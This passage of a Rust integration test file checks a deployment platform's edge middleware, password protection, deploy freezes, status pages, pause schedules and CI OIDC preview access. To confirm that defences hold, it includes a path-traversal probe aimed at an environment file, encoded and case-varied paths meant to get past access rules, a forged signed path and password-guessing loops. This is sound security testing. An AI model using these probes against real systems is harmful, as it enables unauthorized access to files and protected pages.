    assert_eq!(d["plan"]["edge"][0]["paths"], json!(["/admin/*"]), "{d}");
    // Its source, as deployed: the files listed and one read back (a bundle's environment never).
    let src = format!("/v1/apps/services/{id}/environments/production/deploys/{}/source", d["id"].as_str().unwrap());
    let (_, list) = call(&w.api, "GET", &src, None).await;
    let paths: Vec<&str> = list["files"].as_array().unwrap_or_else(|| panic!("{list}")).iter().map(|f| f["path"].as_str().unwrap()).collect();
    assert_eq!(paths, ["index.html", "netlify/edge-functions/auth.ts"], "{list}");
    assert_eq!(call(&w.api, "GET", &format!("{src}?path=index.html"), None).await.1["text"], "<h1>hi</h1>");
    assert_eq!(call(&w.api, "GET", &format!("{src}?path=../env"), None).await.0, StatusCode::BAD_REQUEST);
    // And what the static build serves, from its site's own index.
    let out = src.replace("/source", "/output");
    let (_, files) = call(&w.api, "GET", &out, None).await;
    assert!(files["files"].as_array().unwrap_or_else(|| panic!("{files}")).iter().any(|f| f["path"] == "index.html"), "{files}");
    assert!(call(&w.api, "GET", &format!("{out}?path=index.html"), None).await.1["text"].as_str().is_some_and(|t| !t.is_empty()), "the served page's text");
    let h = host(&call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await.1["url"]);
    let get = |path: String, host: String| {
        let public = w.public.clone();
        async move {
            let resp = public.oneshot(Request::builder().uri(path).header("host", host).body(Body::empty()).unwrap()).await.unwrap();
            let st = resp.status();
            (st, String::from_utf8_lossy(&resp.into_body().collect().await.unwrap().to_bytes()).into_owned())
        }
    };
    // Its functions service isn't there yet: the files answer.
    assert_eq!(get("/admin/users".into(), h.clone()).await, (StatusCode::NOT_FOUND, "<h1>not here</h1>".to_string()), "the site's own 404 page");
    image_service(&w, "shop-fn", json!({"port": 80, "min_instances": 1})).await;
    let mut sent = Value::Null;
    for _ in 0..100 {
        sent = serde_json::from_str(&get("/admin/users?q=1".into(), h.clone()).await.1).unwrap_or(Value::Null);
        if !sent.is_null() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert_eq!((sent["path"].as_str(), sent["edge"]["x-edge-path"].as_str()), (Some("/.roll/edge/auth"), Some("/admin/users?q=1")), "{sent}");
    let next_path = sent["edge"]["x-edge-next"].as_str().unwrap().to_string();
    assert!(next_path.starts_with("/_roll/edge/"), "a path only: the service prefixes its own ROLL_EDGE_BASE: {next_path}");
    // context.next(): the site's own answer for the path after it, on any host, no edge again.
    assert_eq!(get(format!("{next_path}/index.html"), "127.0.0.1".into()).await, (StatusCode::OK, "<!doctype html><title>fake site</title>".to_string()));
    assert!(!get(format!("{next_path}/admin/users"), "127.0.0.1".into()).await.1.contains("/.roll/edge"), "next never runs the edge function again");
    let forged = next_path.rsplit_once('/').unwrap().0.to_string() + "/00000000000000000000000000000000";
    assert_eq!(get(format!("{forged}/index.html"), "127.0.0.1".into()).await.0, StatusCode::NOT_FOUND);
    assert_eq!(get("/assets/app.js".into(), h.clone()).await.1, "start()", "other paths are its files");

    // A server's middleware (Vercel's Routing Middleware): the same, before the service wakes.
    let (_, api) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "api", "source": {"kind": "upload"} }))).await;
    let aid = api["id"].as_str().unwrap().to_string();
    let tree = tempfile::tempdir().unwrap();
    std::fs::write(tree.path().join("package.json"), r#"{"name":"api","scripts":{"start":"node server.js"}}"#).unwrap();
    std::fs::write(tree.path().join("server.js"), "require('http').createServer((q, r) => r.end('hi')).listen(process.env.PORT)").unwrap();
    std::fs::write(tree.path().join("middleware.ts"), "export default (req) => new Response('no');\nexport const config = { matcher: [\"/private/*\"] };\n").unwrap();
    let mut bundle = Vec::new();
    roll_fetch::pack(&mut bundle, &Default::default(), Some(tree.path()), roll_fetch::Limits::default()).unwrap();
    let req = Request::post(format!("/v1/apps/services/{aid}/environments/production/deploys")).header("content-type", "application/gzip").body(Body::from(bundle)).unwrap();
    let d: Value = serde_json::from_slice(&w.api.clone().oneshot(req).await.unwrap().into_body().collect().await.unwrap().to_bytes()).unwrap();
    let d = settled(&w, &aid, "production", d["id"].as_str().unwrap()).await;
    assert_eq!((d["plan"]["edge"][0]["name"].as_str(), &d["plan"]["edge"][0]["paths"]), (Some("middleware"), &json!(["/private/*"])), "{d}");
    let env_api = format!("/v1/apps/services/{aid}/environments/production");
    let h = host(&call(&w.api, "GET", &env_api, None).await.1["url"]);
    // Only the visitors' network: `next()` comes from the functions service's address, and is
    // the visitor's request still (its gates passed on the way in).
    assert_eq!(call(&w.api, "PUT", &env_api, Some(json!({"allow_ips": ["198.51.100.0/24"]}))).await.0, StatusCode::OK);
    let from = |path: String, host: String, addr: &'static str| {
        let public = w.public.clone();
        async move {
            let mut r = Request::builder().uri(path).header("host", host).body(Body::empty()).unwrap();
            r.extensions_mut().insert(axum::extract::ConnectInfo(addr.parse::<std::net::SocketAddr>().unwrap()));
            let resp = public.oneshot(r).await.unwrap();
            let st = resp.status();
            (st, serde_json::from_slice::<Value>(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null))
        }
    };
    image_service(&w, "api-fn", json!({"port": 80, "min_instances": 1})).await;
    let mut sent = Value::Null;
    for _ in 0..100 {
        sent = from("/private/x".into(), h.clone(), "198.51.100.7:4000").await.1;
        if sent["path"] == "/.roll/edge/middleware" {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert_eq!(sent["edge"]["x-edge-path"].as_str(), Some("/private/x"), "{sent}");
    let next_path = sent["edge"]["x-edge-next"].as_str().unwrap().to_string();
    assert!(next_path.contains("/198.51.100.7/"), "signed for the visitor: {next_path}");
    let (st, back) = from(format!("{next_path}/private/x"), "127.0.0.1".into(), "10.9.9.9:4000").await;
    assert_eq!((st, &back["path"]), (StatusCode::OK, &json!("/private/x")), "next() reaches the service itself, as the visitor, never the middleware again: {back}");
    for other in ["/PRIVATE/x", "/%70rivate/x", "/private;a=1/x"] {
        assert_eq!(from(other.into(), h.clone(), "198.51.100.7:4000").await.1["path"], "/.roll/edge/middleware", "{other} as the app reads it");
    }
    let other = from("/public".into(), h.clone(), "198.51.100.7:4000").await.1;
    assert_eq!(other["path"], "/public", "other paths go straight to it: {other}");
    assert_eq!(from("/public".into(), h, "203.0.113.1:4000").await.0, StatusCode::FORBIDDEN, "the allow list still holds for anyone else");
}

/// A password for an environment (Vercel's and Netlify's password protection): roll's page asks
/// for it, the right one sets a session cookie (taken out of what the app sees), a wrong one asks
/// again, each client gets ten tries, and a new password ends the old sessions. Never returned.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_password_lets_visitors_in() {
    let w = world().await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80, "min_instances": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"access": {"password": "short"}}))).await.0, StatusCode::BAD_REQUEST);
    let (st, env) = call(&w.api, "PUT", &base, Some(json!({"access": {"password": "correct horse"}}))).await;
    assert_eq!((st, env["private"].as_bool(), env["password"].as_bool()), (StatusCode::OK, Some(true), Some(true)), "{env}");
    assert!(!env.to_string().contains("argon2"), "never returned: {env}");
    let h = host(&env["url"]);
    let send = |method: &'static str, path: &'static str, cookie: Option<String>, body: Option<String>, ip: &'static str| {
        let mut r = Request::builder().method(method).uri(path).header("host", h.clone());
        if let Some(c) = cookie {
            r = r.header("cookie", c);
        }
        if body.is_some() {
            r = r.header("content-type", "application/x-www-form-urlencoded");
        }
        let mut req = r.body(body.map(Body::from).unwrap_or_else(Body::empty)).unwrap();
        req.extensions_mut().insert(axum::extract::ConnectInfo(format!("{ip}:40000").parse::<std::net::SocketAddr>().unwrap()));
        let public = w.public.clone();
        async move {
            let resp = public.oneshot(req).await.unwrap();
            let st = resp.status();
            let set = resp.headers().get("set-cookie").and_then(|v| v.to_str().ok()).map(|c| c.split(';').next().unwrap_or("").to_string());
            let loc = resp.headers().get("location").and_then(|v| v.to_str().ok()).map(str::to_string);
            (st, set, loc, String::from_utf8_lossy(&resp.into_body().collect().await.unwrap().to_bytes()).into_owned())
        }
    };
    let (st, _, _, page) = send("GET", "/docs?x=1", None, None, "203.0.113.5").await;
    assert!(st == StatusCode::UNAUTHORIZED && page.contains("type=password") && page.contains("value=\"/docs?x=1\""), "{st} {page}");
    let (st, set, _, page) = send("POST", "/__roll/password", None, Some("password=nope&to=%2Fdocs".into()), "203.0.113.5").await;
    assert!(st == StatusCode::UNAUTHORIZED && set.is_none() && page.contains("Wrong password"), "{st}");
    let (st, set, loc, _) = send("POST", "/__roll/password", None, Some("password=correct+horse&to=%2Fdocs".into()), "203.0.113.5").await;
    assert_eq!((st, loc.as_deref()), (StatusCode::SEE_OTHER, Some("/docs")));
    let session = set.unwrap();
    assert!(session.starts_with("roll_pass_production="), "{session}");
    let (st, _, _, body) = send("GET", "/docs", Some(format!("{session}; theme=dark")), None, "203.0.113.5").await;
    let app: Value = serde_json::from_str(&body).unwrap_or(Value::Null);
    assert_eq!((st, app["cookie"].as_str()), (StatusCode::OK, Some("theme=dark")), "in, and the cookie is roll's: {body}");
    // Ten tries a client: the eleventh wrong one waits.
    for _ in 0..10 {
        send("POST", "/__roll/password", None, Some("password=guess".into()), "198.51.100.7").await;
    }
    assert_eq!(send("POST", "/__roll/password", None, Some("password=correct+horse".into()), "198.51.100.7").await.0, StatusCode::TOO_MANY_REQUESTS);
    assert_eq!(send("POST", "/__roll/password", None, Some("password=correct+horse".into()), "203.0.113.5").await.0, StatusCode::SEE_OTHER, "another client isn't held");
    // The same password put again (Terraform and the dashboard send `access` whole): the session stays.
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"access": {"password": "correct horse"}}))).await.0, StatusCode::OK);
    assert_eq!(send("GET", "/docs", Some(session.clone()), None, "203.0.113.5").await.0, StatusCode::OK, "the same password ends no session");
    // A new password: the old session ends.
    call(&w.api, "PUT", &base, Some(json!({"access": {"password": "battery staple"}}))).await;
    assert_eq!(send("GET", "/docs", Some(session), None, "203.0.113.5").await.0, StatusCode::UNAUTHORIZED);
}

/// A deploy freeze (GitLab's freeze periods): a person's deploy is refused with its reason, or
/// goes through with `override` (audited); a hook's deploy builds to `ready` beside the live one,
/// as a hold's, and putting it live needs the override too; rolling back to what was live is
/// never frozen; lifting it deploys as ever.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_deploy_freeze_holds_deploys_but_never_a_rollback() {
    let w = world().await;
    let (svc, first) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    let first = first["id"].as_str().unwrap().to_string();
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"freeze": {"windows": [{"from": "fri 17", "to": "mon 09:00"}]}}))).await.0, StatusCode::BAD_REQUEST);
    let (_, env) = call(&w.api, "PUT", &base, Some(json!({"freeze": {"reason": "the launch"}}))).await;
    assert_eq!((env["frozen"].as_bool(), env["freeze"]["reason"].as_str()), (Some(true), Some("the launch")), "{env}");
    let (st, r) = call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({"image": "nginx:1.28"}))).await;
    assert!(st == StatusCode::CONFLICT && r["code"] == "frozen" && r.to_string().contains("deploys are frozen: the launch"), "{st} {r}");
    assert_eq!(call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await.0, StatusCode::CONFLICT);
    // A hook (automation): built beside the live one, not put live.
    let (_, h) = call(&w.api, "POST", &format!("{base}/hook"), None).await;
    let (st, d) = call(&w.api, "POST", &format!("{}?image=nginx:1.28", h["path"].as_str().unwrap()), None).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{d}");
    let held = d["id"].as_str().unwrap().to_string();
    assert_eq!(settled(&w, &id, "production", &held).await["status"], "ready");
    // Putting that never-live build live is a deploy: refused without override.
    assert_eq!(call(&w.api, "POST", &format!("{base}/deploys/{held}/rollback"), None).await.0, StatusCode::CONFLICT);
    // With override: through, and in the audit log.
    assert_eq!(call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({"image": "nginx:1.28", "override": true}))).await.0, StatusCode::BAD_REQUEST, "the header, never the body (roll-access reads the header)");
    let r = Request::builder().method("POST").uri(format!("{base}/deploys")).header("content-type", "application/json").header("x-roll-override", "1").body(Body::from(json!({"image": "nginx:1.28"}).to_string())).unwrap();
    let resp = w.api.clone().oneshot(r).await.unwrap();
    let st = resp.status();
    let d: Value = serde_json::from_slice(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(st, StatusCode::ACCEPTED, "{d}");
    assert_eq!(settled(&w, &id, "production", d["id"].as_str().unwrap()).await["status"], "active");
    let (_, activity) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/activity"), None).await;
    assert!(activity.as_array().unwrap().iter().any(|e| e["kind"] == "audit.freeze.overridden"), "{activity}");
    // A rollback is the way out: never frozen.
    let (st, rb) = call(&w.api, "POST", &format!("{base}/deploys/{first}/rollback"), None).await;
    assert!(st.is_success(), "{rb}");
    assert_eq!(settled(&w, &id, "production", rb["id"].as_str().unwrap()).await["status"], "active");
    // Lifted: deploys as ever.
    call(&w.api, "PUT", &base, Some(json!({"freeze": null}))).await;
    assert_eq!(call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await.0, StatusCode::ACCEPTED);
}

/// A project's status page (Better Stack's, Instatus'): its checks, up or down and their days, on
/// its own public name (HTML and `/status.json`), with nothing but names on it, and its incidents;
/// gone when deleted.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_status_page_shows_the_projects_checks() {
    let w = world().await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80, "min_instances": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let env = format!("/v1/apps/services/{id}/environments/production");
    call(&w.api, "PUT", &env, Some(json!({"checks": [{"name": "home", "path": "/secret-health", "every_s": 60}]}))).await;
    let page = format!("/v1/apps/projects/{}/status-page", w.project);
    assert_eq!(call(&w.api, "GET", &page, None).await.0, StatusCode::NOT_FOUND);
    assert_eq!(call(&w.api, "PUT", &page, Some(json!({"items": [{"service": "svc_notmine00000", "check": "home"}]}))).await.0, StatusCode::BAD_REQUEST);
    let board = format!("/v1/apps/projects/{}/board", w.project);
    assert_eq!(call(&w.api, "PUT", &board, Some(json!({"panels": [{"service": "svc_notmine00000", "metric": "cpu"}]}))).await.0, StatusCode::BAD_REQUEST, "a board takes only the project's own");
    let (st, p) = call(&w.api, "PUT", &page, Some(json!({"title": "Acme status"}))).await;
    assert_eq!(st, StatusCode::OK, "{p}");
    let h = host(&p["url"]);
    assert!(h.starts_with("status-"), "{p}");
    // A check runs (the pass a minute on), its day counted.
    let t0 = code_sql::now_ms() + 3_600_000;
    w.apps.cron_pass(t0).await;
    let get = |path: &'static str| {
        let public = w.public.clone();
        let h = h.clone();
        async move {
            let resp = public.oneshot(Request::builder().uri(path).header("host", h).body(Body::empty()).unwrap()).await.unwrap();
            let st = resp.status();
            (st, String::from_utf8_lossy(&resp.into_body().collect().await.unwrap().to_bytes()).into_owned())
        }
    };
    let mut j = Value::Null;
    for _ in 0..200 {
        j = serde_json::from_str(&get("/status.json").await.1).unwrap_or(Value::Null);
        if j["items"][0]["up"] == true {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!((j["title"].as_str(), j["up"].as_bool(), j["items"][0]["name"].as_str(), j["items"][0]["uptime"].as_f64()), (Some("Acme status"), Some(true), Some("web · home"), Some(100.0)), "{j}");
    let (st, html) = get("/").await;
    assert!(st == StatusCode::OK && html.contains("Acme status") && html.contains("web · home") && html.contains("Everything is up"), "{html}");
    assert!(!html.contains("secret-health") && !j.to_string().contains("secret-health"), "names only, never a path");
    // Incidents: a missed heartbeat opens one (once however many passes) and its next ping
    // resolves it; a person posts their own and updates it, on `/status.json` and the Atom feed.
    let (_, e) = call(&w.api, "PUT", &env, Some(json!({"heartbeats": [{"name": "backup", "every_s": 3600}]}))).await;
    let ping = format!("/__roll/{}", e["heartbeat_urls"]["backup"].as_str().unwrap().split_once("/__roll/").unwrap().1);
    let late = code_sql::now_ms() + 3_900_000;
    w.apps.cron_pass(late).await;
    w.apps.cron_pass(late + 60_000).await;
    let (_, list) = call(&w.api, "GET", &format!("{page}/incidents"), None).await;
    let open: Vec<&Value> = list["incidents"].as_array().unwrap().iter().filter(|i| i["resolved_at"].is_null()).collect();
    assert_eq!((open.len(), open[0]["title"].as_str(), open[0]["automatic"].as_bool()), (1, Some("web · backup is down"), Some(true)), "{list}");
    w.public.clone().oneshot(Request::builder().uri(ping).header("host", host(&svc["environments"][0]["url"])).body(Body::empty()).unwrap()).await.unwrap();
    let (_, list) = call(&w.api, "GET", &format!("{page}/incidents"), None).await;
    assert!(list["incidents"][0]["resolved_at"].is_i64(), "{list}");
    let (st, inc) = call(&w.api, "POST", &format!("{page}/incidents"), Some(json!({"title": "Slow checkouts", "text": "We're looking into slow checkouts."}))).await;
    assert_eq!(st, StatusCode::CREATED, "{inc}");
    let iid = inc["id"].as_str().unwrap();
    assert_eq!(call(&w.api, "POST", &format!("{page}/incidents/{iid}/updates"), Some(json!({"state": "resolved", "text": "Fixed: a slow query."}))).await.0, StatusCode::NO_CONTENT);
    let j: Value = serde_json::from_str(&get("/status.json").await.1).unwrap();
    let mine = j["incidents"].as_array().unwrap().iter().find(|i| i["id"] == iid).unwrap();
    assert_eq!((mine["state"].as_str(), mine["updates"].as_array().map(Vec::len)), (Some("resolved"), Some(2)), "{j}");
    let feed = get("/feed.xml").await.1;
    assert!(feed.starts_with("<?xml") && feed.contains("Slow checkouts: resolved"), "{feed}");
    // On a domain of its own once its DNS checks out; no service can take that name, and it
    // goes with the page.
    let own = format!("{page}/domain");
    let (st, d) = call(&w.api, "POST", &own, Some(json!({"hostname": "status.acme.dev"}))).await;
    assert_eq!((st, d["status"].as_str()), (StatusCode::CREATED, Some("pending")), "{d}");
    let at = |path: &'static str| {
        let public = w.public.clone();
        async move { public.oneshot(Request::builder().uri(path).header("host", "status.acme.dev").body(Body::empty()).unwrap()).await.unwrap().status() }
    };
    assert_eq!(at("/status.json").await, StatusCode::NOT_FOUND, "not before it's verified");
    w.dns.add("_roll-challenge.status.acme.dev", "TXT", d["token"].as_str().unwrap());
    assert_eq!(call(&w.api, "POST", &format!("{own}/verify"), None).await.1["status"], "active");
    let (_, again) = call(&w.api, "POST", &own, Some(json!({"hostname": "status.acme.dev"}))).await;
    assert_eq!((again["status"].as_str(), again["token"].clone()), (Some("active"), d["token"].clone()), "the same name again changes nothing");
    assert_eq!(at("/status.json").await, StatusCode::OK);
    assert_eq!(call(&w.api, "POST", &format!("{env}/domains"), Some(json!({"hostname": "status.acme.dev"}))).await.0, StatusCode::CONFLICT);
    // Kept by its address when changed; gone when deleted.
    let (_, p2) = call(&w.api, "PUT", &page, Some(json!({"title": "Acme"}))).await;
    assert_eq!(p2["url"], p["url"]);
    assert_eq!(call(&w.api, "DELETE", &page, None).await.0, StatusCode::NO_CONTENT);
    assert_eq!(get("/status.json").await.0, StatusCode::NOT_FOUND);
    assert_eq!((at("/status.json").await, call(&w.api, "GET", &own, None).await.0), (StatusCode::NOT_FOUND, StatusCode::NOT_FOUND));
}

/// Paused by the clock (Railway's app sleeping): an environment's `pause_schedule` pauses it as a
/// window starts and resumes it as the window ends; a person's resume inside a window holds.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_pause_schedule_pauses_and_resumes_an_environment() {
    use chrono::Timelike;
    let w = world().await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80, "min_instances": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    let at = |t: chrono::DateTime<chrono::Utc>| format!("{} {:02}:{:02}", t.format("%a").to_string().to_lowercase(), t.hour(), t.minute());
    let now = chrono::Utc::now();
    let around = json!({"windows": [{"from": at(now - chrono::Duration::hours(1)), "to": at(now + chrono::Duration::hours(1))}]});
    let elsewhere = json!({"windows": [{"from": at(now + chrono::Duration::hours(3)), "to": at(now + chrono::Duration::hours(4))}]});
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"pause_schedule": {"windows": []}}))).await.0, StatusCode::BAD_REQUEST);
    call(&w.api, "PUT", &base, Some(json!({"pause_schedule": around}))).await;
    let ms = code_sql::now_ms();
    w.apps.cron_pass(ms).await;
    assert!(call(&w.api, "GET", &base, None).await.1["paused"].as_bool().unwrap_or(false), "its window: paused");
    // A person resumes it inside the window: theirs holds.
    call(&w.api, "PUT", &base, Some(json!({"paused": false}))).await;
    w.apps.cron_pass(ms + 60_000).await;
    assert!(!call(&w.api, "GET", &base, None).await.1["paused"].as_bool().unwrap_or(false), "a person's resume holds");
    // The window over (a schedule elsewhere now): the mark goes; the next window pauses again.
    call(&w.api, "PUT", &base, Some(json!({"pause_schedule": elsewhere}))).await;
    w.apps.cron_pass(ms + 120_000).await;
    call(&w.api, "PUT", &base, Some(json!({"pause_schedule": around}))).await;
    w.apps.cron_pass(ms + 180_000).await;
    assert!(call(&w.api, "GET", &base, None).await.1["paused"].as_bool().unwrap_or(false));
    // Its window ends: resumed by the schedule that paused it.
    call(&w.api, "PUT", &base, Some(json!({"pause_schedule": elsewhere}))).await;
    w.apps.cron_pass(ms + 240_000).await;
    assert!(!call(&w.api, "GET", &base, None).await.1["paused"].as_bool().unwrap_or(false));
}

/// A team's own tests send a preview's snapshots to roll previews (`POST /__roll/snapshot`): only
/// with the project's bypass secret, a PNG of at most 2 MiB, never reaching the app.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_previews_snapshot_goes_to_roll_previews_with_the_bypass() {
    struct Snaps(Mutex<Vec<(String, String, usize)>>);
    #[async_trait]
    impl apps_control::integrations::PreviewSnapshots for Snaps {
        async fn snapshot(&self, _service: &str, env: &str, name: &str, head: Option<&str>, png: bytes::Bytes) -> apps_control::Result<Value> {
            if name.is_empty() {
                return Err(apps_control::Error::BadRequest("a snapshot has a name".into()));
            }
            if head.is_some_and(|h| h != "abc") {
                return Err(apps_control::Error::Conflict("the preview serves abc".into()));
            }
            self.0.lock().push((env.to_string(), name.to_string(), png.len()));
            Ok(json!({ "page": "snap:".to_string() + name, "head": "abc" }))
        }
    }
    let w = world().await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80})).await;
    // A pv- environment is roll previews' own (its preview by that name): nobody but the
    // operator (roll previews, in process) makes one, by a PUT or a deploy.
    let as_person = |method: &str, path: String, body: Value| {
        let mut r = Request::builder().method(method).uri(path).header("content-type", "application/json").body(Body::from(body.to_string())).unwrap();
        r.extensions_mut().insert(roll_auth::SignedIn { user: "usr_ada".into(), handle: "ada".into(), admin: false, code_owner: None, session: "ses_1".into() });
        let api = w.api.clone();
        async move { api.oneshot(r).await.unwrap().status() }
    };
    let envs = format!("/v1/apps/services/{}/environments", svc["id"].as_str().unwrap());
    assert_eq!(as_person("PUT", format!("{envs}/pv-someone"), json!({"ephemeral": true})).await, StatusCode::FORBIDDEN);
    assert_eq!(as_person("POST", format!("{envs}/pv-someone/deploys"), json!({})).await, StatusCode::NOT_FOUND);
    let pv = format!("/v1/apps/services/{}/environments/pv-1", svc["id"].as_str().unwrap());
    let bypass = "ci-bypass-secret-0123456789";
    let sha = { use sha2::Digest; sha2::Sha256::digest(bypass.as_bytes()).iter().map(|b| format!("{b:02x}")).collect::<String>() };
    let (_, e) = call(&w.api, "PUT", &pv, Some(json!({"ephemeral": true, "access": {"signed_in": false, "token": "visitor-token-0123456789abc", "bypass_sha256": sha}}))).await;
    let h = host(&e["url"]);
    let send = |name: &str, secret: Option<&str>, body: Vec<u8>| {
        let mut r = Request::builder().method("POST").uri(format!("/__roll/snapshot?name={name}")).header("host", &h);
        if let Some(s) = secret {
            r = r.header("x-roll-preview-bypass", s);
        }
        let public = w.public.clone();
        let req = r.body(Body::from(body)).unwrap();
        async move {
            let resp = public.oneshot(req).await.unwrap();
            let st = resp.status();
            (st, serde_json::from_slice::<Value>(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null))
        }
    };
    let png = || { let mut v = b"\x89PNG\r\n\x1a\n".to_vec(); v.extend_from_slice(&[0u8; 100]); v };
    assert_eq!(send("home", Some(bypass), png()).await.0, StatusCode::NOT_FOUND, "no roll previews here: the app's own path");
    let snaps = Arc::new(Snaps(Mutex::new(Vec::new())));
    w.apps.set_preview_snapshots(snaps.clone());
    assert_eq!(send("home", None, png()).await.0, StatusCode::UNAUTHORIZED);
    assert_eq!(send("home", Some("not-it"), png()).await.0, StatusCode::UNAUTHORIZED);
    assert_eq!(send("home", Some(bypass), b"GIF89a".to_vec()).await.0, StatusCode::BAD_REQUEST, "a PNG");
    assert_eq!(send("home", Some(bypass), vec![0x89; 3 << 20]).await.0, StatusCode::PAYLOAD_TOO_LARGE);
    let (st, v) = send("home", Some(bypass), png()).await;
    assert_eq!((st, v["page"].as_str()), (StatusCode::CREATED, Some("snap:home")), "{v}");
    assert_eq!(*snaps.0.lock(), [("pv-1".to_string(), "home".to_string(), 108)]);
    assert_eq!(send("", Some(bypass), png()).await.0, StatusCode::BAD_REQUEST, "roll previews' own refusal");
    assert_eq!(send("home&head=0dd", Some(bypass), png()).await.0, StatusCode::CONFLICT, "a picture of an older head: roll previews' head check");
}

/// CI opens a private preview with its own OIDC token (roll previews' `bypass_issuers`, #1652):
/// a token from the issuer for the rule's subject gets in and the app never sees it; a wrong
/// subject, audience or key gets the gate's 401, as does any token with no key fetcher or on a
/// fork's preview. Only the operator (roll previews) sets the issuers, and a shared issuer's
/// subject names one repo.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn ci_opens_a_private_preview_with_its_oidc_token() {
    use base64::Engine as _;
    use p256::ecdsa::{Signature, SigningKey, signature::Signer};
    const ISS: &str = "https://ci.acme.test";
    struct Issuer(String);
    impl roll_oidc::Fetch for Issuer {
        fn get(&self, url: &str, _limit: usize) -> Result<Vec<u8>, Box<dyn std::error::Error + Send + Sync>> {
            match url.strip_prefix(ISS) {
                Some("/.well-known/openid-configuration") => Ok(json!({ "issuer": ISS, "jwks_uri": format!("{ISS}/jwks") }).to_string().into_bytes()),
                Some("/jwks") => Ok(self.0.clone().into_bytes()),
                _ => Err(format!("{url} isn't this test's issuer").into()),
            }
        }
    }
    let b64 = |b: &[u8]| base64::engine::general_purpose::URL_SAFE_NO_PAD.encode(b);
    let (ci_key, other_key) = (SigningKey::from_slice(&[7u8; 32]).unwrap(), SigningKey::from_slice(&[9u8; 32]).unwrap());
    let point = ci_key.verifying_key().to_encoded_point(false);
    let jwks = json!({ "keys": [{ "kty": "EC", "crv": "P-256", "kid": "ci", "use": "sig", "x": b64(point.x().unwrap()), "y": b64(point.y().unwrap()) }] }).to_string();
    let now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_secs() as i64;
    let token = |key: &SigningKey, sub: &str, aud: &str| {
        let head = b64(json!({ "alg": "ES256", "kid": "ci", "typ": "JWT" }).to_string().as_bytes());
        let claims = json!({ "iss": ISS, "aud": aud, "sub": sub, "iat": now - 10, "nbf": now - 10, "exp": now + 300 });
        let signed = format!("{head}.{}", b64(claims.to_string().as_bytes()));
        let sig: Signature = key.sign(signed.as_bytes());
        format!("{signed}.{}", b64(&sig.to_bytes()))
    };

    let w = world().await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80})).await;
    let pv = format!("/v1/apps/services/{}/environments/pv-1", svc["id"].as_str().unwrap());
    let put = |body: Value, person: bool| {
        let mut r = Request::builder().method("PUT").uri(&pv).header("content-type", "application/json").body(Body::from(body.to_string())).unwrap();
        if person {
            r.extensions_mut().insert(roll_auth::SignedIn { user: "usr_ada".into(), handle: "ada".into(), admin: true, code_owner: None, session: "ses_1".into() });
        } else {
            r.extensions_mut().insert(roll_auth::Operator);
        }
        let api = w.api.clone();
        async move {
            let resp = api.oneshot(r).await.unwrap();
            let st = resp.status();
            (st, serde_json::from_slice::<Value>(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null))
        }
    };
    let visitors = "visitor-token-0123456789abc";
    let rule = json!({ "issuer": ISS, "audience": "roll-previews", "subject": "repo:acme/web:*" });
    let (st, e) = put(json!({"ephemeral": true, "access": {"token": visitors, "bypass_issuers": [rule]}}), false).await;
    assert_eq!((st, &e["bypass_issuers"]), (StatusCode::OK, &json!([rule])), "{e}");
    assert_eq!(put(json!({"access": {"token": visitors, "bypass_issuers": [rule]}}), true).await.0, StatusCode::FORBIDDEN, "a person's");
    let github_wide = json!({ "issuer": "https://token.actions.githubusercontent.com", "audience": "roll-previews", "subject": "repo:*" });
    assert_eq!(put(json!({"access": {"token": visitors, "bypass_issuers": [github_wide]}}), false).await.0, StatusCode::BAD_REQUEST, "open to every repo of GitHub's");
    let (_, d) = call(&w.api, "POST", &format!("{pv}/deploys"), Some(json!({}))).await;
    settled(&w, svc["id"].as_str().unwrap(), "pv-1", d["id"].as_str().unwrap()).await;
    let h = host(&e["url"]);
    let open = |token: String| {
        let req = Request::builder().uri("/hello").header("host", &h).header("x-roll-preview-oidc", token).body(Body::empty()).unwrap();
        let public = w.public.clone();
        async move {
            let resp = public.oneshot(req).await.unwrap();
            let st = resp.status();
            (st, serde_json::from_slice::<Value>(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null))
        }
    };
    let ours = "repo:acme/web:environment:preview/pr-1";
    assert_eq!(open(token(&ci_key, ours, "roll-previews")).await.0, StatusCode::UNAUTHORIZED, "no key fetcher: no token opens it");
    w.apps.set_oidc_fetch(Arc::new(Issuer(jwks)));
